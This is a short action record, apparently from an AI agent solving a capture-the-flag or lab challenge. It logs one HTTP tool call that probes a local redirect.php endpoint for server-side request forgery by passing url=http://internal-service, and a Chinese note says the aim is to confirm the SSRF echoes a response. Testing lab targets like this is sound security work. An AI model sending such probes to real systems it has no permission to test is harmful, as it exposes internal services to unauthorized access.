# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to variants if no flag","directly_call_identifier":"ssrf_verify_internal_service","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"url=http://internal-service","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32832/redirect.php"},"next_movements":[{"content":"验证 /redirect.php?url=http://internal-service SSRF 回显","id":"ssrf_verify","op":"doing"}]}
```

